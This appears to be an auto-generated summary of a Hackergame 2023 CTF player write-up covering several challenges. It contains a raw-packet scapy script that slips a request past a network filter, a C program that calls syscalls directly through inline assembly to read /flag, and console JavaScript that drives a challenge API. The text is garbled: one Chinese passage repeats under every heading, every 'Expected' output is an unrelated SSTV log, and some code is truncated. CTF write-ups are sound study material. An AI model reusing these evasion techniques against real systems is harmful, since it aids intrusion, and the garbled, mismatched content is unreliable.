# Hackergame 2023 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3D2A60C6AD60F130`
> Repository: USTC-Hackergame/hackergame2023-writeups
> Original path: players/L4wr3ncE/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/L4wr3ncE/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

https://www.json.org/json-en.html https://john-millikin.com/json-is-not-a-yaml-subset https://lobste.rs/s/equcp2/json_is_not_yaml_subset https://news.ycombinator.com/item?id=31406473 https://news.ycombinator.com/item?id=30052128 https://metacpan.org/pod/JSON::XS#JSON-and-YAML https://hitchdev.com/strictyaml/why/implicit-typing-removed/ https://www.infoworld.com/article/3669238/7-yaml-gotchas-to-avoidand-how-to-avoid-them.html 组委会模拟器 赛后看到其他选手 writeup 里提到用 tampermonkey 代劳点击撤回，感觉自己在 console 里写 js 调接口真的好笨 = = 第一次尝试无脑 deleteMessage 发现会检测到时空穿梭，于是就给请求加上了对应的延时，然后就过了 赛博井字棋 想想吃了三天大瘪才做出来这条新手村里的题真的是不应当...... 标准的只在前端做交互的验证，但后端不验证数据 俩做法 1. js 删掉不给下重复棋的两行，点一条直线上的格子强行去 overwrite 棋盘就能过 2. 手工发包，本质没差 比较蠢的是有人 r

## Concept

https://www.json.org/json-en.html https://john-millikin.com/json-is-not-a-yaml-subset https://lobste.rs/s/equcp2/json_is_not_yaml_subset https://news.ycombinator.com/item?id=31406473 https://news.ycombinator.com/item?id=30052128 https://metacpan.org/pod/JSON::XS#JSON-and-YAML https://hitchdev.com/strictyaml/why/implicit-typing-removed/ https://www.infoworld.com/article/3669238/7-yaml-gotchas-to-avoidand-how-to-avoid-them.html 组委会模拟器 赛后看到其他选手 writeup 里提到用 tampermonkey 代劳点击撤回，感觉自己在 console 里写 js 调接口真的好笨 = = 第一次尝试无脑 deleteMessage 发现会检测到时空穿梭，于是就给请求加上了对应的延时，然后就过了 赛博井字棋 想想吃了三天大瘪才做出来这条新手村里的题真的是不应当...... 标准的只在前端做交互的验证，但后端不验证数据 俩做法 1. js 删掉不给下重复棋的两行，点一条直线上的格子强行去 overwrite 棋盘就能过 2. 手工发包，本质没差 比较蠢的是有人 r

## Objective

Reproduce the documented solution for Hackergame 2023 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- JSON is not a subset of YAML!!!!
- JSON is not a subset of YAML!!!! (command 2)
- JSON is not a subset of YAML!!!! (command 3)
- 5-6 问

## Tools

python, strings, file, wireshark, john, git, docker

## Phases

### analysis: JSON is not a subset of YAML!!!!

https://www.json.org/json-en.html https://john-millikin.com/json-is-not-a-yaml-subset https://lobste.rs/s/equcp2/json_is_not_yaml_subset https://news.ycombinator.com/item?id=31406473 https://news.ycombinator.com/item?id=30052128 https://metacpan.org/pod/JSON::XS#JSON-and-YAML https://hitchdev.com/strictyaml/why/implicit-typing-removed/ https://www.infoworld.com/article/3669238/7-yaml-gotchas-to-avoidand-how-to-avoid-them.html 组委会模拟器 赛后看到其他选手 writeup 里提到用 tampermonkey 代劳点击撤回，感觉自己在 console 里写 js 调

```javascript
const data = await fetch("/api/getMessages", {
  method: "POST",
  credentials: "same-origin",
}).then((resp) => resp.json());

for (let i = 0; i  resp.json())
  .then(json => console.log(json.flag))
```

**Expected:** JSON: SHOULD not have duplicated keys
YAML1.1: not specified 
YAML1.2: MUST not
...
PS G:\> sstv.exe -d .\insect.wav -o .\result.png
[sstv] Searching for calibration header... Found!
[sstv] Detected SSTV mode Scottie 2
[sstv] Decoding image...   [######################################################################################] 100%
[sstv] Drawing image data...
[sstv] ...Done!

### analysis: JSON is not a subset of YAML!!!! (command 2)

https://www.json.org/json-en.html https://john-millikin.com/json-is-not-a-yaml-subset https://lobste.rs/s/equcp2/json_is_not_yaml_subset https://news.ycombinator.com/item?id=31406473 https://news.ycombinator.com/item?id=30052128 https://metacpan.org/pod/JSON::XS#JSON-and-YAML https://hitchdev.com/strictyaml/why/implicit-typing-removed/ https://www.infoworld.com/article/3669238/7-yaml-gotchas-to-avoidand-how-to-avoid-them.html 组委会模拟器 赛后看到其他选手 writeup 里提到用 tampermonkey 代劳点击撤回，感觉自己在 console 里写 js 调

```python
ip = IP(dst="{target_ip}")
sport = random.randint(1024, 65535)

syn = TCP(sport=sport, dport=18082, flags="S", seq=4284154802, options=[(253, "GET / HTTP"), ('NOP', 0)])

synack = sr1(ip/syn)

ack = TCP(sport=sport, dport=18082, flags="A", seq=synack.ack, ack=synack.seq + 1, options=[(253, "GET / HTTP"), ('NOP', 0)])

send(ip/ack)

data = "POST / HTTP/1.1\r\nHost: {target_ip}:18082\r\nContent-Length: {YOUR_TOKEN_LENGTH}\r\n\r\n{YOUR_TOKEN_HERE}"

req = TCP(sport=sport, dport=18082, flags="PA", seq=synack.ack, ack=synack.seq + 1, options=[(253, "GET / HTTP"), ('NOP', 0)])

send(ip/req/Raw(load=data))
```

**Expected:** JSON: SHOULD not have duplicated keys
YAML1.1: not specified 
YAML1.2: MUST not
...
PS G:\> sstv.exe -d .\insect.wav -o .\result.png
[sstv] Searching for calibration header... Found!
[sstv] Detected SSTV mode Scottie 2
[sstv] Decoding image...   [######################################################################################] 100%
[sstv] Drawing image data...
[sstv] ...Done!

### analysis: JSON is not a subset of YAML!!!! (command 3)

https://www.json.org/json-en.html https://john-millikin.com/json-is-not-a-yaml-subset https://lobste.rs/s/equcp2/json_is_not_yaml_subset https://news.ycombinator.com/item?id=31406473 https://news.ycombinator.com/item?id=30052128 https://metacpan.org/pod/JSON::XS#JSON-and-YAML https://hitchdev.com/strictyaml/why/implicit-typing-removed/ https://www.infoworld.com/article/3669238/7-yaml-gotchas-to-avoidand-how-to-avoid-them.html 组委会模拟器 赛后看到其他选手 writeup 里提到用 tampermonkey 代劳点击撤回，感觉自己在 console 里写 js 调

Documented artifact:
asciinema play asciinema_restore.rec > test

**Expected:** JSON: SHOULD not have duplicated keys
YAML1.1: not specified 
YAML1.2: MUST not
...
PS G:\> sstv.exe -d .\insect.wav -o .\result.png
[sstv] Searching for calibration header... Found!
[sstv] Detected SSTV mode Scottie 2
[sstv] Decoding image...   [######################################################################################] 100%
[sstv] Drawing image data...
[sstv] ...Done!

### analysis: 5-6 问

因为题目有讲到学长那天晚上将继续他的学术之旅，打算乘船欣赏东京的迷人夜景和闪耀的彩虹大桥（Rainbow Bridge），千万不要被游船和彩虹大桥骗到了！这句话精简句子成分以后是学长要继续学术之旅啊！所以我们应该先去看statphys28的日程安排！发现当天晚上学长是需要进行一个 banquet，那 banquet 的具体安排是啥呢，我们可以在 events -> banquet 找到这个神秘的行程，可以看到这个 banquet 确实是要坐船夜游东京的，那就是跟题目 hint 对上了。随后页面上写着的 meeting point 是在 South side of Yasuda Auditorium，任意翻译工具或者 Google 一下得知就是知名的安田讲堂 图片留意到有很明显的马里奥元素和大大一个 Nintendo 的 Logo，一下子就有两个分歧路线了，“我”是要去大阪的 USJ 里的任天堂乐园呢？还是东京的 Nintendo tokyo 呢，仔细一看图里 Nintendo Logo 底下写着 Tokyo，立即确定他要去的是位于涩谷的 Nintendo tokyo。那么很明显，东京都

```python
import cv2
import numpy as np
with open("C:/Users/Lawrence/Desktop/hackergame/video_stream_restore/video.bin", "rb") as f:
     images = np.fromfile(f, dtype=np.uint8)
while True:
    frame_height = int(input("frame_height"))
    frame_width = int(input("frame_width"))
    images.resize((200, frame_height, frame_width, 3))
    test = cv2.cvtColor(images[50], cv2.COLOR_BGR2RGB)
    cv2.imshow('resolution_test', test)
    cv2.waitKey(0)
```

### analysis: 5-6 问 (command 2)

因为题目有讲到学长那天晚上将继续他的学术之旅，打算乘船欣赏东京的迷人夜景和闪耀的彩虹大桥（Rainbow Bridge），千万不要被游船和彩虹大桥骗到了！这句话精简句子成分以后是学长要继续学术之旅啊！所以我们应该先去看statphys28的日程安排！发现当天晚上学长是需要进行一个 banquet，那 banquet 的具体安排是啥呢，我们可以在 events -> banquet 找到这个神秘的行程，可以看到这个 banquet 确实是要坐船夜游东京的，那就是跟题目 hint 对上了。随后页面上写着的 meeting point 是在 South side of Yasuda Auditorium，任意翻译工具或者 Google 一下得知就是知名的安田讲堂 图片留意到有很明显的马里奥元素和大大一个 Nintendo 的 Logo，一下子就有两个分歧路线了，“我”是要去大阪的 USJ 里的任天堂乐园呢？还是东京的 Nintendo tokyo 呢，仔细一看图里 Nintendo Logo 底下写着 Tokyo，立即确定他要去的是位于涩谷的 Nintendo tokyo。那么很明显，东京都

```python
import cv2
import numpy as np
with open("C:/Users/Lawrence/Desktop/hackergame/video_stream_restore/video.bin", "rb") as f:
     images = np.fromfile(f, dtype=np.uint8)
frame_height = 759
frame_width = 427
images.resize((200, frame_height, frame_width, 3))
current_frame = 0
while True:
    test = cv2.cvtColor(images[current_frame], cv2.COLOR_BGR2RGB)
    current_frame = current_frame + 1
    cv2.imshow('replay', test)
    cv2.waitKey(0)
```

### analysis: 5-6 问 (command 3)

因为题目有讲到学长那天晚上将继续他的学术之旅，打算乘船欣赏东京的迷人夜景和闪耀的彩虹大桥（Rainbow Bridge），千万不要被游船和彩虹大桥骗到了！这句话精简句子成分以后是学长要继续学术之旅啊！所以我们应该先去看statphys28的日程安排！发现当天晚上学长是需要进行一个 banquet，那 banquet 的具体安排是啥呢，我们可以在 events -> banquet 找到这个神秘的行程，可以看到这个 banquet 确实是要坐船夜游东京的，那就是跟题目 hint 对上了。随后页面上写着的 meeting point 是在 South side of Yasuda Auditorium，任意翻译工具或者 Google 一下得知就是知名的安田讲堂 图片留意到有很明显的马里奥元素和大大一个 Nintendo 的 Logo，一下子就有两个分歧路线了，“我”是要去大阪的 USJ 里的任天堂乐园呢？还是东京的 Nintendo tokyo 呢，仔细一看图里 Nintendo Logo 底下写着 Tokyo，立即确定他要去的是位于涩谷的 Nintendo tokyo。那么很明显，东京都

```c
#include 
#include 
#include 
#include 

int syscall_open(char *path, long oflag)
{
    int fd = -1;
    #ifdef __i386__
    __asm__ (
             "mov $5, %%eax;" // Open syscall number
             "mov %1, %%ebx;" // Address of our string
             "mov %2, %%ecx;" // Open mode
             "mov $0, %%edx;" // No create mode
             "int $0x80;"     // Straight to ring0
             "mov %%eax, %0;" // Returned file descriptor
             :"=r" (fd)
             :"m" (path), "m" (oflag)
             :"eax", "ebx", "ecx", "edx"
             );
    #elif __amd64__
    __asm__ (
             "mov $2, %%rax;" // Open syscall number
             "mov %1, %%rdi;" // Address of our string
             "mov %2, %%rsi;" // Open mode
             "mov $0, %%rdx;" // No create mode
             "syscall;"       // Straight to ring0
             "mov %%eax, %0;" // Returned file descriptor
             :"=r" (fd)
             :"m" (path), "m" (oflag)
             :"rax", "rdi", "rsi", "rdx"
             );
    #endif
    return fd;
 }

int main(void)
{
    char buffer[256];
    int fd = syscall_open("/flag", O_RDONLY);
    if (fd == -1) {
        fprintf(stderr, "open failed\n");
        return NULL;
    }
    read(fd, buffer, sizeof(buffer));
    close(fd);
    fprintf(stdout, "%s", buffer);
    return 0;
}
```

## Source

- Repository: `USTC-Hackergame/hackergame2023-writeups`
- Path: `players/L4wr3ncE/README.md`
- Commit: `8e142735f69af817f0ce323fac6dfc576dd8f8ef`
- URL: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/L4wr3ncE/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
